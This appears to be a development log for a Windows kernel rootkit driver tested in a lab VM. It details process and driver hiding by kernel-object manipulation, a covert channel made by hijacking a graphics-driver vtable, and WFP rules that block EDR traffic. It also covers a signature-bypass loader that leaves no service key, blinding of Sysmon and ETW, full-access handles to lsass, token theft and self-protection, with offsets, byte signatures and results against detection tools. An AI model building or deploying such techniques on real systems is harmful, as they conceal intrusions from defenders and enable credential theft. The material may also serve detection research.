### Entry math (validated against handle 4 and the probe's own PID)

- Handle index = `id >> 2` (PID/TID are multiples of 4).
- 16-byte entries, 8 bits per level, **high bits first**: level 1 ->
  leaf = `base[idx >> 8]`, entry = `leaf + (idx & 0xFF) * 16`.
- Entry low qword: bits 20..63 = `ObjectPointerBits`;
  `obj = ((lo >> 20) << 4) | 0xFFFF000000000000`.
- Bits 0..19 must be preserved (they include the entry state bits).

### Hiding a slot: decoy object, not NULL

Zeroing `ObjectPointerBits` is **not** safe. Measured on this build:

- `PsLookupProcessByProcessId` (nt+0x8E6F10) does: `ExpLookupHandleTableEntry`
  -> lock `cmpxchg16b` on the entry -> `ExGetHandlePointer` ->
  `movzx eax, byte ptr [obj]` -> `and al,7Fh` / `cmp al,3`
  (dispatcher-header type must be Process).
- With a zeroed slot the decoded pointer is `0xFFFF000000000000` and that
  read is unguarded: **bugcheck 0x3B** (`SYSTEM_SERVICE_EXCEPTION`,
  `PsLookupProcessByProcessId+0x100`), hit as soon as anything calls
  `OpenProcess(<hidden pid>)` or another PID lookup. A blanked entry in a
  process-private table gave **0x50** the same way.

The driver instead points the slot at a benign object:

1. `ZwCreateEvent(..., NULL name)` + `ObReferenceObjectByHandle` -> a
   long-lived, unnamed event object (`g_cidDecoy`).
2. Rewrite only the `ObjectPointerBits` of the hidden PID/TID slots to that
   object, keeping bits 0..19.
3. Kernel lookups then take the type-mismatch path:
   `ObfDereferenceObject(obj)` + `STATUS_INVALID_CID (0xC000000B)` - a clean
   error, no crash. From user mode `OpenProcess(hidden)` fails with
   **error 87** (`ERROR_INVALID_PARAMETER`).
4. A raw walk of the CID table sees an Event object at that slot, not a
   process/thread, so it is skipped as "not a process".

Original qwords are saved (`g_cidSave`, 512 slots) and restored by:
`State=0` (next 250 ms tick), driver unload, and process exit. Exit is caught
with `PsSetCreateProcessNotifyRoutineEx` (`info == NULL`): the
`ActiveProcessLinks` node is re-linked **first**, then the CID slots are
restored, so the kernel's own `RemoveEntryList` and CID-handle close see a
consistent state.

### Callback arrays are unregistered while idle

`State=1` registers the Cm and Ob callbacks; `State=0` **unregisters** them
(`regcb=0 objcb=0` in `KM_STATUS`) instead of merely ignoring events, so the
callback arrays an ARK enumerates are empty when the driver is off.

### Measured on UMBRA-LAB (build 10.0.26300.0, testsigning=No, DSE active)

| Check | State=1 (dummy hidden) | State=0 |
|---|---|---|
| `KM_STATUS hidden` | 1 | 0 |
| `kmprobe` PROC_DUMMY / NT_PROC | 0 / 0 | 1 / 1 (`wincache_dummy.exe pid=...` found) |
| `KM_STATUS regcb, objcb` | 1, 1 | **0, 0** |
| `CID found / level / okSys` | 1 / 1 / 1 | 1 / 1 / 1 |
| `CID_IO myEntryOk / myDecoded == myExpected` | 1 / equal | 1 / equal |
| `CID saveN` | 2 (proc + 1 thread) | **0** (restored) |
| `kmprobe --pid <hidden>` | `OPEN_TERMINATE_OK=0 err=87`, no bugcheck | `OPEN_TERMINATE_OK=1`, `TERMINATE_CALL_OK=1` |
| Driver after the probe | `RUNNING` | `RUNNING` |

Exit path: a second matching process (`wincache_temp.exe`, sleeps 9 s) was
hidden and then exited by itself -> notify restored the link and the CID
slots, `hidden` went back to 1 (the long-lived dummy), no minidump.

### Diagnosing the bugchecks (method that actually worked)

1. The dump is a kernel minidump (`"PAGE"`). `BugCheckCode` at header+0x38,
   parameters at header+0x40..0x60, `PsLoadedModuleList` at +0x20.
2. nt base = `PsLoadedModuleList - 0xEF57B0` (RVA from the PDB).
3. The guest kernel PDB is already cached by `DseLoader`
   (`%TEMP%\dbg\sym\ntkrnlmp.pdb\<GUID+Age>\ntkrnlmp.pdb`); copy it out and
   resolve the IP with a DbgHelp tool (`SymFromName` / nearest public
   symbol; `SymFromAddr` returns 87 for a PDB-only module, enumerate with
   `SymEnumSymbols` instead).
4. wincache_km's own base is found in the dump by searching for its
   `SizeOfImage` (0x33000) in the LDR entry block.

### SessionProcessLinks: attempted, reverted (bugcheck 0x139)

`EPROCESS.SessionProcessLinks` is at **0x230** on this build (0x58 bytes after
`ActiveProcessLinks`; `ThreadListHead` at 0x370, both from the 26300 PDB).
WTS/session enumeration walks that list, so it is a second place a hidden
process stays visible.

Attempt: unlink the node on hide (saving `prev`/`next`), re-insert between the
saved neighbours on `State=0` / exit. Result: **bugcheck 0x139**
(`KERNEL_SECURITY_CHECK_FAILURE`, arg1 = 3, LIST_ENTRY corruption) during the
`State=0` unhide on UMBRA-LAB (`122226-13328-01.dmp`).

Likely cause: the session list is only walked/edited under the session lock;
our unlocked unlink + re-insert creates a transient `Flink->Blink != node`
state that the kernel's checked list traversal fast-fails on. No lock is
available to the driver for this list, so the change was reverted
(`git checkout`, driver rebuilt). `SessionProcessLinks` and
`ThreadList` cross-checks stay open until a lock-safe method is found
(e.g. deferred/single-node relink, or patching the session enumeration path).

### Trap to avoid

`ObGetObjectType` on a pointer that only passed `MmIsAddressValid` crashes
(bugcheck 0x50): the header/type-index read is unguarded. Type checks inside
the CID walk are limited to pointers decoded from the real table.

## Syscall comms channel (dxgkrnl vtable, 293871)

The device object (`\Device\WincacheKm`) is what an ARK "device stack" tab
shows. To have a channel that leaves no object of its own, the driver hijacks
an indirect call the kernel already makes: `dxgkrnl!NtValidateCompositionSurfaceHandle`
(triggered from ring 3 through `win32u!NtValidateCompositionSurfaceHandle`)
resolves a handle, reads an inner object at `outer+0x10`, takes its vtable
pointer `*(inner)` and calls `_guard_dispatch_icall(vtable[0], inner)`.
PatchGuard never sees a code page change - only a data pointer in a pool
object.

### Driver side (`CommPid`, `CommHandle` in `Parameters`)

1. Worker tick sees `CommPid`/`CommHandle`, `KeStackAttachProcess` to that PID
   and `ObReferenceObjectByHandle(handle, 0, NULL, KernelMode, ...)` (no type
   check -> the DxgkComposition object).
2. `inner = *(outer + 0x10)`; `vt = *(inner)`; sanity-check `vt[0]` lies inside
   a module from `PsLoadedModuleList` (abort if not, never write on garbage).
3. Clones 8 vtable entries into non-paged pool, sets clone[0] = `KmCommHook`
   and swaps the object's vtable pointer. Original pointer + clone are kept.
4. Cleared `CommPid` or driver unload restores the original vtable pointer and
   drops the object reference. The driver keeps its own reference, so the
   surface can be closed by the process and the object stays valid.

### Hook side

- Current thread: `ETHREAD.TrapFrame` at `_KTHREAD+0x90` (26300 PDB).
- `_KTRAP_FRAME.PreviousMode` at `+0x28`, `_KTRAP_FRAME.Rsp` at `+0x180`.
- Syscall arguments 5 and 6 sit on the user stack: `[Rsp+0x28]` and
  `[Rsp+0x30]` (`ProbeForRead` first).
- `arg5 == 0x4D4D4F434B435257` ("WRCKCOMM") -> the call is ours: `arg6` is a
  user `KM_COMM_IO { cmd, result, data[2048] }`; `cmd 0` copies `KM_STATUS`,
  `cmd 1` runs `KmReloadPolicy()` + `KmApplyProcHiding()`, `cmd 2` is the kernel
  read (`data`: `KM_READ_REQ` in, `KM_READ_IO` out), `cmd 3` is the handle open
  (`data`: `KM_HANDLE_REQ` in, `KM_HANDLE_IO` out) - same code paths as
  `IOCTL_KM_READ`/`IOCTL_KM_HANDLE` (`KmCommExtra`). Hook returns 0 (the
  syscall ends with `0xC000000D` - the command still ran).
- `result` carries a stage marker for the short commands (`0x101/0x102` read,
  `0x201..0x205` handle open) and `KM_STATUS.commDbg` is a bitmask of the
  hook's early exits / exceptions (0x1 no trap frame, 0x10 PreviousMode,
  0x1000 probe fault, 0x10000 magic mismatch, 0x1000000 exception inside the
  command, 0x10000000 completed) - that is what identified the re-hook bug.
- Any other call (normal composition validation or any other process) gets
  `return 1`, the original behaviour.

### Ring 3 side (`km/wcchan.c`)

`dcomp!DCompositionCreateSurfaceHandle(GENERIC_ALL, NULL, &h)` creates the
surface; `win32u!NtValidateCompositionSurfaceHandle` is called through a
6-argument prototype so the compiler plants arg5/arg6 at `[rsp+0x28]` /
`[rsp+0x30]` itself - no inline asm. `wcchan serve` publishes
`CommPid`/`CommHandle` (DWORDs), waits one tick, then sends cmd 0, cmd 1 and
cmd 0 again, and removes the two values on exit.

Extended commands: `wcchan serve -read <pid> [addr] [size]` (cmd 2, prints
`READ` line, hex dump and `CHAN_ASC`) and `wcchan serve -hget <pid>` (cmd 3,
prints `HGET st/access/handle`, `CHAN_NAME` and `CHAN_RPM` at the image base
read with cmd 2).

### Measured with the named device off (`DevOn` absent, `State=1`)

| Step | Result |
|---|---|
| `wcchan serve -read 892 0 16` | `cmd2 st=0xC000000D`, `READ pid=892 base=0x7FF675FC0000 st2=0x0 got=16`, `CHAN_ASC="MZ.............."` |
| `wcchan serve -read 892 0 64` | `got=64`, `CHAN_ASC="MZ......................@......................................."` |
| `wcchan serve -hget 892` | `cmd3 ... st=0x0 access=0x1FFFFF handle=0x164 res=0x205`, `name=...\lsass.exe`, `CHAN_RPM=1 err=0 MZ` |
| same boot, `kmprobe --read 892 0 16` | `READ_IOCTL_FAIL=2`, `IOCTL_OPEN_FAIL=2` (device does not exist) |
| `DevOn=1` (IOCTL path, after the refactor) | `READ pid=892 base=0x7FF675FC0000 st=0x0 got=16`; `HGET st=0x0 access=0x1FFFFF handle=0xD0`, `HGET_RPM=1 MZ` |
| 5 back-to-back `serve -hget` after the fix | 5/5 `st=0x0 res=0x205`, `commCalls 1 -> 6 -> 11 -> 16 -> 21` (5 hooked calls per run) |

### Bug found while measuring the channel commands (stale hook on a new comm process)

Back-to-back `wcchan serve` runs failed ~50% of the time: the output buffer
came back as the echoed request (`st` = the pid, `result=0`) and the status
read was all zeros. `commDbg=0x10000000` (no exception, hook completed) plus
`commCalls` not counting those calls showed the hook was not invoked at all:
the worker only re-hooked on `(!g_commHooked && commPid)`, so when a new
process published a new `CommPid`/`CommHandle` before the 250 ms tick saw
`CommPid==0`, the hook stayed on the previous (dead) surface object and every
command went to the original function.
Fix: remember the installed `(CommPid, CommHandle)` tuple, re-hook
(uninstall + install) whenever either value changes, and in
`KmCommUninstall` restore the vtable only if `*(PVOID*)inner == clone`
(guards against the surface object having been freed/reused).

`KmHandleOpen` uses `PsLookupProcessByProcessId` + `ObOpenObjectByPointer(proc,
0, NULL, acc, *PsProcessType, KernelMode, &h)` instead of `ZwOpenProcess`: the
win32k syscall path runs with thread `PreviousMode == UserMode`, so
`ZwOpenProcess` would probe the kernel-stack `OBJECT_ATTRIBUTES` as a user
pointer. `ObOpenObjectByPointer(AccessMode=KernelMode)` takes no probe and no
access check, and the handle (no `OBJ_KERNEL_HANDLE`) still lands in the
current process, usable from user mode.

### Measured on UMBRA-LAB (26300, testsigning=No, DSE active)

| Step | Result |
|---|---|
| `DCompositionCreateSurfaceHandle` | `hr=0`, `h=0x160` |
| baseline `NtValidateCompositionSurfaceHandle(h,0,0,0,0,0)` | `st=0xC000000D` |
| `wcchan serve` -> cmd 0 | `st=0xC000000D`, `result=0`, `KM_STATUS` filled (`en=1 deny=1 hidden=1 pol=1 regcb=1 objcb=1 cid=1 commHooked=1 commCalls=1`) |
| cmd 1 (reload) | `result=0` |
| second cmd 0 | `commCalls=3` |
| after `wcchan` removes `CommPid` | `kmprobe` -> `KM_COMM hooked=0 calls=3` (auto-unhook) |
| second `serve` run | `commHooked=1`, `commCalls=4 -> 6`, driver `RUNNING`, no minidump |

The IOCTL device still exists as a fallback/test path; the syscall channel
needs no handle of its own beyond the composition surface borrow.

## WFP EDR silencer (291154)

`WfpOn` + `WfpPort` (default 443) + `WfpApps` (REG_MULTI_SZ of image paths, the
first 8 are used) in `Parameters` make the driver install its own WFP block
filters from kernel mode - no `New-NetFirewallRule`, so MDE tamper protection
and its GPO-merging rules are not involved.

Implementation (`KmWfpInstall`):

1. `FwpmEngineOpen0(NULL, RPC_C_AUTHN_WINNT, NULL, &session, &engine)` with
   `session.kernelMode = TRUE` and `FWPM_SESSION_FLAG_DYNAMIC` (closing the
   engine removes every object created in it).
2. `FwpmSubLayerAdd0` with a private sublayer `{7b1c5e0a-3d47-4b8e-9f61-2ac8d0e5f311}`
   weight 0x8000.
3. Per app path the `FWPM_CONDITION_ALE_APP_ID` blob is built in kernel:
   `\??\` + DOS path -> `ZwOpenFile` -> `ObQueryNameString` -> UTF-16 NT path
   + NUL, **lower-cased**. `FwpmGetAppIdFromFileName0` (user mode) returns the
   same canonical lower-case form (`\device\harddiskvolume4\umbralab\km\t_wfp.exe\0`),
   and WFP compares the blob byte-wise - mixed case silently matches nothing.
4. Two filters per app (`FWPM_LAYER_ALE_AUTH_CONNECT_V4` and `_V6`):
   `ALE_APP_ID == blob` AND `IP_REMOTE_PORT == WfpPort` AND `IP_PROTOCOL == 6`
   (TCP), action `FWP_ACTION_BLOCK`, weight `FWP_EMPTY`.
5. `WfpOn=0`, driver unload or engine close (`FWPM_SESSION_FLAG_DYNAMIC`) removes
   the filters.

Measured on UMBRA-LAB (26300, `WfpApps = C:\UmbraLab\km\t_wfp.exe`, port 443):

| State | `kmprobe` | `t_wfp.exe` (listed) `1.1.1.1:443` | `t_wfp_b.exe` (not listed) |
|---|---|---|---|
| baseline (no filter) | - | `CONNECT ok=1` | `CONNECT ok=1` |
| `WfpOn=1` | `KM_WFP on=1 filters=2 err=0x0` | `CONNECT timeout/blocked` | `CONNECT ok=1` |
| `WfpOn=0` | `KM_WFP on=0 filters=0` | `CONNECT ok=1` | - |
| `WfpOn=1` again | `KM_WFP on=1 filters=2 err=0x0` | `CONNECT timeout/blocked` | - |

Pitfalls hit on the way: `ZwOpenFile` needs an NT path (`\??\C:\...`), a raw
DOS path returns `0xC000003B` (`KM_WFP err=0x23b`); and the lower-case blob
form above.

## Kernel-side loader (wcboot, 276912)

Goal: a payload with **no service key and no named DriverObject**. `wcboot.sys`
is a throw-away bootstrap driver; it loads `wincache_km.sys` with the internal
`MmLoadSystemImageEx`, calls its DriverEntry against a hand-built DRIVER_OBJECT
and then fails its own DriverEntry on purpose so the kernel rolls the wcboot
registration back.

Flow (UMBRA-LAB 26300, `sc create wcboot type= kernel binPath= ...wcboot.sys` then
`DseLoader.exe --svc wcboot`):

1. `DseLoader` patches `SeCiCallbacks+0x20` (-> `ZwFlushInstructionCache`) and runs
   `sc start wcboot`; the patch stays active while wcboot's DriverEntry runs, so
   the inner `MmLoadSystemImageEx` signature check passes. DSE is restored after.
2. `wcboot!DriverEntry`:
   - nt base from `PsLoadedModuleList` (first entry), image size from `+0x40`.
   - `MmLoadSystemImageEx` is **not exported** (absent from `ntoskrnl.lib` and the
     WDK headers) - located by a 30-byte prologue signature, unique in the 26300
     image (`rva 0x9F40A0`: `48 8b c4 48 89 58 18 48 89 50 10 48 89 48 08 55 56 57
     41 54 41 55 41 56 41 57 48 8d 68 b9`). Note the real signature takes 7 slots
     the way `IopLoadDriver` calls it: `(FileName, 0, 0, 0, 0, &DriverSection,
     &BaseAddress)` (arg5 at `[rsp+20]`, arg6 `[rsp+28]`, arg7 `[rsp+30]`), not the
     6-arg form usually documented.
   - builds the DRIVER_OBJECT by hand in non-paged pool (0x178 bytes =
     DRIVER_OBJECT 0x150 + DRIVER_EXTENSION 0x50 contiguous): `Type=4|Size=0x150`,
     `DriverExtension=&ext`, `ext.DriverObject=d`, `DriverStart=base`,
     `DriverSize=SizeOfImage`, `DriverSection=sec`,
     `DriverInit=base+AddressOfEntryPoint`. The object is **never inserted into the
     object manager**: no `\Driver\<name>` entry, no handle.
   - calls `DriverInit(d, &path)` -> returns 0.
   - returns `STATUS_UNSUCCESSFUL`: `IopLoadDriver` cleans up wcboot's own
     DriverObject + LDR entry, and `sc start` reports **error 31** (expected).
3. `wincache_km!DriverEntry` runs unchanged except it clears
   `DO_DEVICE_INITIALIZING` itself (there is no `IopReadyDeviceObjects` in this
   path), creates `\Device\WincacheKm` + `\DosDevices\WincacheKm`, unlinks its own
   LDR entry, registers the callbacks and starts the worker.
4. `sc delete wcboot` removes the only service key that existed.

Pitfalls fixed on the way:

- `RtlImageNtHeader` is **not declared** in ntimage.h of WDK 10.0.26100.0: an
  implicit declaration made the caller truncate the returned pointer
  (`movsxd rdi, eax`), so `[rdi+0x50]` faulted -> bugcheck `0x1000007E`,
  IP at wcboot rva 0x14D9. Replaced by manual header parsing
  (`IMAGE_DOS_HEADER` + `e_lfanew` -> `IMAGE_NT_HEADERS64`).
- Without a `Parameters` key `KmReloadPolicy` returned early **before**
  `InterlockedIncrement(&g_tick)`, so `KmApplyProcHiding`'s 4-tick debounce never
  elapsed and no process was hidden. Fix: tick `g_tick` on the no-key path too
  (the worker keeps running; `reloads` stays at 1).
- `FltRegisterFilter` returns `0xC0000034` (STATUS_OBJECT_NAME_NOT_FOUND) when
  the driver has no service key -> the minifilter does not attach in the wcboot
  path (`KM_STATUS filter=0`). Everything else (DKOM hiding, Ob/Cm callbacks,
  PspCidTable decoy, syscall channel) works.

Measured after the final build (no diagnostics, 5 consecutive loads clean):

| check | result |
|---|---|
| `MmLoadSystemImageEx` | `st=0`, payload base mapped, `DriverEntry -> 0` |
| service key `wincache_km` | absent (`sc query` 1060, reg path not found) |
| `\Driver` directory | 104 objects, `hits=0` for wincache/wcboot |
| `SystemModuleInformation` | 169 modules, `hits=0` |
| `kmprobe` | `KM_STATUS enabled=1 deny=1 linksOff=0x1D8 hidden=1 filter=0 regcb=1 objcb=1` |
| hidden dummy | `PROC_DUMMY_VISIBLE=0`, `NT_PROC_DUMMY_VISIBLE=0`, `hiddenPid=6476` |
| PspCidTable | `CID found=1 level=1 okSys=1 myEntryOk=1 thHid=1` |
| after `sc delete wcboot` | driver still loaded and functional, no service keys left |

Known risk (registered, not root-caused): two sporadic bugchecks appeared during
development of this path - `0x18` REFERENCE_BY_POINTER (19:58) and `0x139`
arg1=3 LIST_ENTRY corruption (20:04) in 2 of ~10 load attempts; the following 5
loads (clean build, dummy + probe each time) produced no minidump. The payload
has no unload path in this mode (reboot only): nothing is registered that could
unload it.

- EtwTiOn v1: the data scan dereferenced a candidate pointer inside `__try/__except`
  and bugchecked `0x50` (arg1 = the bogus pointer, arg3 inside ntoskrnl memcpy) - the
  exception was not caught. Replaced with `MmIsAddressValid` + qword reads (no fault at
  all); the scan then found the handle on the first tick (`etwErr=0`). Two minidumps
  from that build are still under `C:\Windows\Minidump` in the VM (not in the repo).

## 2026-12-24 revalidation - rebuilt toolchain + hardened control device

Same UMBRA-LAB VM (Windows 11 build 26300.10251), all artifacts rebuilt on the host
with the new `scripts/vsenv.ps1` (MSVC 14.52.37025, WDK 10.0.26100.0, driver signed
with the existing `CN=WraithCache Dev Test` cert thumbprint `AFDA5E77...`), loaded
through `DseLoaderP.exe --svc wincache_km` after `poc_setup.ps1`. `poc_setup.ps1`
service path, `testsigning` No (DSE bypassed by PSKD64), Sysmon present.

| step | reading |
|---|---|
| `DseLoaderP.exe --svc wincache_km` | PSKD64 started, DSE disabled, `sc start wincache_km` OK, DSE restored, loader cleaned up; `sc query` RUNNING |
| State=0, `DevOn` absent, `kmprobe` | `IOCTL_OPEN_FAIL=2`, `AUX_OPEN_FAIL=2`, `CID_OPEN_FAIL=2` (no device - default) |
| `DevOn=1`, elevated `kmprobe` | `KM_STATUS enabled=0 deny=1 linksOff=0x0 hidden=0 polLoaded=1 filter=1 regcb=0 objcb=0 dev=1` with the new `0x22A0xx` codes |
| `DevOn=1`, elevated `devlist try` | `OPEN \.\WincacheKm OK (err=0)`, `OPEN \.\wincachekm OK (err=0)` |
| `DevOn=1`, standard user (`wcstd`) `kmprobe` | `IOCTL_OPEN_FAIL=5`, `AUX_OPEN_FAIL=5`, `CID_OPEN_FAIL=5` (ACCESS_DENIED) |
| `DevOn=1`, standard user `devlist try` | `OPEN \.\WincacheKm FAIL (err=5)` both spellings |
| `DevOn=0` | `devlist try` err=2, `kmprobe` `IOCTL_OPEN_FAIL=2` (device + symlink gone within the 250 ms tick) |
| State=1 + `wincache_dummy.exe` | `tasklist` empty for wincache, `PROC_DUMMY_VISIBLE=0`, `NT_PROC_DUMMY_VISIBLE=0`, `KM_STATUS ... hidden=1 filter=1 regcb=1 objcb=1`, `KM_OB hiddenPid=660`, `KM_CIDF found=1 thHid=1`, `REG_SVC_KEY_VISIBLE=0`, `FILE_OPEN_OK=0 err=2`, `REGVAL_SECRET_QUERY_RC=2` |
| State=0 | everything visible again: `PROC_DUMMY_VISIBLE=1`, `REG_SVC_KEY_VISIBLE=1`, `FILE_OPEN_OK=1`, tasklist shows dummy, file dir back |
| `wcchan serve -read lsass 0 16` (DevOn=0) | `cmd2 ... st2=0x0 got=16`, `4D 5A 90 00 ...`, `CHAN_ASC="MZ.............."` |
| `wcchan serve -hget lsass` | `cmd3 ... HGET st=0x0 access=0x1FFFFF handle=0x168`, `CHAN_RPM=1 err=0 MZ` |
| `kmprobe --read lsass 0 16` (DevOn=1) | `READ pid=892 base=0x7FF79B4C0000 st=0x0 got=16`, `READ_ASC="MZ.............."` |
| `kmprobe --hget lsass` | `HGET pid=892 st=0x0 access=0x1FFFFF handle=0xC8`, `HGET_NAME ... lsass.exe` |
| `EtwTiOn=1` | `etw=1 etwErr=0 etwEn=1 etwVar=0xFFFFF8058ACFFD78 etwEntry=0xFFFFA809C1EFFF00 etwGuid=0xFFFFA809C1766BB0 etwHandle=0x0` |
| `EtwTiOn=0` | `etw=0 etwEn=1 etwHandle=0xFFFFA809C1EFFF00` (same ETW_REG_ENTRY), `whoami` OK |
| `BlindOn=1` + `BlockProcs=wincache_dummy.exe` | start of dummy succeeds, `blkP=0`; `KM_STATUS ... blind=1 bmask=0x0 berr=0` |
| `BlindOn=0` | dummy start refused, `blkP=1`, `blind=0` |
| `SelfProtect=1` | `selfp=1`, `sc stop wincache_km` -> **1052**, `reg delete` service key -> access denied |
| State=0 then `sc stop` / `sc delete` | stop OK (exit 0), service deleted (`sc query` 1060), `fltmc filters` has no wincache filter, no new event 41/1001 after the load |

Device hardening rows match `docs/DEVICE_SECURITY.md`. Note: `>nul` redirection inside
scripts launched through `VBoxManage guestcontrol` returns cmd's "input redirection not
supported" error and skips the line - the poc `.cmd` files were replayed command by
command for this run. Cleanup: `wcstd` user deleted, test `.cmd` copies deleted.

Second pass on the same reload (State=1, `DevOn=1`, `ppltest.exe` = copy of
`PING.EXE`, running `-n 60 127.0.0.1`):

| step | reading |
|---|---|
| `ProtectImages=ppltest.exe`, `ProtectLevel=0x61`, `ProtectSig=0x62`, `ProtectSec=0xc` | `kmprobe --ppl 1912` -> `PPL pid=1912 ok=1 prot=0x61 sig=98 sec=12`, `KM_STATUS ... ppl=1 pplOff=0x5FA` |
| `kmprobe --pid 1912` | `PROTECTED_PID=1912 OPEN_TERMINATE_OK=0 err=5` |
| `StealImages=ppltest.exe` | `kmprobe --tok 1912` -> `TOK_TOKEN_FAIL=5` (SYSTEM token not openable), `KM_STATUS ... tok=1 tokOff=0x248` |
| `WfpOn=1` alone (no `WfpApps`) | `KM_WFP on=0 filters=0` - `KmWfpInstall` needs the app list, silent no-op |
| `WfpApps=C:\UmbraLab\km\t_wfp.exe`, `WfpPort=443` | `KM_WFP on=1 filters=2 err=0x0 apps=1` |
| `WfpOn=0` | `KM_WFP on=0 filters=0 err=0x0 apps=1` |

Cleanup after the pass: `State=0` -> `sc stop wincache_km` (exit 0) -> `sc delete`
(1060 on query), `fltmc filters` clean, `ppltest` gone, `wc_r2.cmd` deleted. Event log:
no new `41`/`1001` after the 12:14:02 boot entry recorded before the run.

## 2026-12-24 independent round (levels B/C)

Same VM (26300.10251). Driver loaded via service path (`poc_setup.ps1` +
`DseLoaderP.exe --svc wincache_km`), `State=1`, `DevOn=1`, three
`wincache_dummy.exe` instances started and hidden (`KM_STATUS ... hidden=3`).
Tools that are not part of this repo: PowerShell/.NET, `tasklist`, `fltmc`,
`reg`, Sysinternals Process Explorer + `procexp64.exe`, WinDbg `kd.exe`
10.0.26100.6584 (from the Windows Kits Debuggers, copied into the guest) and
Sysmon (already installed, `SysmonDrv` at 385201).

### B - built-in OS commands

`wc_indep.ps1` run inside the guest, State=1 (hidden) vs State=0 (control):

| check | State=1 | State=0 |
|---|---|---|
| `tasklist /fi "imagename eq wincache_dummy.exe"` | 0 hits | 3 hits |
| `Get-CimInstance Win32_Process -Filter "Name LIKE 'wincache%'"` | 0 | 3 |
| `[Diagnostics.Process]::GetProcesses()` filtered `wincache*` | 0 | 3 |
| `Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services` filtered `wincache*` | 0 (and the .NET enumeration throws `IOException: No more data available` mid-way - the Cm callback breaks the enumeration) | 1 |
| `reg query ...\wincache_km\Parameters` | rc=1 (not found) | rc=0 |
| `Test-Path C:\ProgramData\WinCache` | False | True |
| `Get-ChildItem C:\ProgramData\WinCache` | path not found | OK |
| `[IO.File]::ReadAllText('C:\ProgramData\WinCache\hidden.bin')` | file not found | OK |
| `wmic` | not present on Win11 26300 (deprecated) | - |

`fltmc filters` (both states) lists the minifilter:

```
wincache_km                             5       370080         0
```

and `fltmc instances` shows `wincache_km  370080  WRCK Instance` (5 instances).
The minifilter is **not hidden** - independent detection vector, present at
State=0 as well (it is registered at load).

### C - Process Explorer (Sysinternals)

Started in the console session via a scheduled task (`-accepteula`), window
titled `Process Explorer - Sysinternals: www.sysinternals.com [UMBRALAB\lab]
(Administrator)`. Status bar at State=1: `Processes: 150`; after `State=0`:
`Processes: 153` (the three dummies appear). Screenshots in the session (not
committed).

### C - Sysmon (independent driver with its own notify callback)

| step | Sysmon `Microsoft-Windows-Sysmon/Operational` Event ID 1 for `wincache_dummy` |
|---|---|
| `BlindOn=0`, start dummy | logged (`SYSMON_EVT1_HITS=2`) |
| `BlindOn=1`, start dummy (`hidden=2`, `blind=1 bmask=0x0 berr=0`) | **no new event** (count stayed 2) |
| `BlindOn=0`, start dummy | logged again (`SYSMON_EVT1_HITS=4` over a wider window; `blkP=1` after the block fired) |

### C - WinDbg `kd` local kernel debugging

`bcdedit /debug on` + reboot, then `kd.exe -kl -c ".reload; lm m wincache*;
!process 0 0 wincache_dummy; !process 0 0; ...; q"` inside the guest
(`kdexts.dll`/`exts.dll`/`kext.dll` copied from `Debuggers\x64\winxp` into
`C:\UmbraLab\kd\winext`, symbols via `srv*C:\UmbraLab\kd\sym*https://msdl...`).

- `lm m wincache*` -> empty (driver loaded and hiding, absent from
  `PsLoadedModuleList`); `lm m wc*` -> only `wcifs`.
- `!process 0 0 wincache_dummy` -> no match.
- `!process 0 0` printed 90 processes in ~7.5 minutes (local kd is slow per
  process) with no `wincache_dummy` row, then the guest bugchecked.

**Bugcheck at 09:45:52 (uptime 10:33, ~9.5 min after `State=1`):**

```
Bugcheck 00000109 CRITICAL_STRUCTURE_CORRUPTION
arg1 a3a01759`17d4b807  arg2 b3b723df`6a588cd0  arg3 ffffc484`fb018080  arg4 0x1a
```

`dt nt!_EPROCESS ffffc484`fb018080` in `C:\Windows\MEMORY.DMP`:
`UniqueProcessId 0x1a74 (6772)`, `Image: wincache_dummy.exe`,
`ActiveProcessLinks [ 0xfffff802`a4706a30 - 0xffffc484`ff8f1258 ]`.
The flagged object is the hidden dummy's process object. Attribution is open:
PatchGuard (KPP checks process-list integrity - the DKOM unlink) or the local
kd session; `kb` had only the `nt!KeBugCheckEx` frame. The earlier logs
(`docs/SCOREBOARD.md`, this file) show this workload was only run for 2
minutes; this is the first long run and it ended here.

Postmortem in the same dump (`kd -z C:\Windows\MEMORY.DMP`):

- `!process 0 0 wincache_dummy` -> no match (DKOM-unlinked object is not in
  `PsActiveProcessHead`, though the object exists at the address above)
- `lm m wincache*` -> empty (driver not in `PsLoadedModuleList` at crash time)

Not run in this round: MemProcFS/Volatility (only the crash dump is available,
no live acquisition from VirtualBox), WinObj, Process Hacker, Process Monitor,
WPA/ETW, Fibratus (installed at `C:\Program Files\Fibratus\Bin`).

Cleanup: `bcdedit /debug off`, `sc delete wincache_km`, scheduled task removed,
test scripts (`wc_*.cmd/.ps1`) deleted; `C:\UmbraLab\kd` + Sysinternals
binaries left in the guest for the next round.
